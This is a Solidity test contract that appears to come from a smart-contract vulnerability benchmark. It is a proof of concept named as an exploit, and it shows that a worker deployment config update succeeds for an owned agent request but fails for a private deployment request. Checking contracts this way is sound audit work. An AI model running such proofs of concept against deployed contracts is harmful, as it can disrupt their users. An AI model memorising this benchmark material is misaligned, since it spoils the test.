// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L08_r1 is ExhibitHarness {
    address internal constant CREATOR = address(0xC0FFEE);
    address internal constant PRIVATE_WORKER = address(0xBEEF);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
    }

    function _createOwnedAgentRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(CREATOR);
        req = blueprint.createAgentWithToken(pid, "proposal", PRIVATE_WORKER, "server", address(mockToken));
    }

    function _createPrivateRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(CREATOR);
        req = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, "proposal", PRIVATE_WORKER, "server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupPayment();

        bytes32 pid1 = keccak256(abi.encodePacked("proj1"));
        bytes32 pid2 = keccak256(abi.encodePacked("proj2"));

        bytes32 req1 = _createOwnedAgentRequest(pid1);
        bytes memory dataBefore = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid1, req1, "config"
        );
        vm.prank(CREATOR);
        bool okBefore = _probe("updateWorkerDeploymentConfig", address(blueprint), dataBefore);
        assertTrue(okBefore, "baseline update failed");

        bytes32 req2 = _createPrivateRequest(pid2);
        bytes memory dataAfter = abi.encodeWithSignature(
            "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
            address(mockToken), pid2, req2, "config"
        );
        vm.prank(CREATOR);
        bool okAfter = _probe("updateWorkerDeploymentConfig", address(blueprint), dataAfter);
        assertFalse(okAfter, "operation still works");

        vm.prank(PRIVATE_WORKER);
        bool okWorker = _probe("privateWorkerUpdate", address(blueprint), dataAfter);
        assertFalse(okWorker, "private worker update succeeded");
    }
}
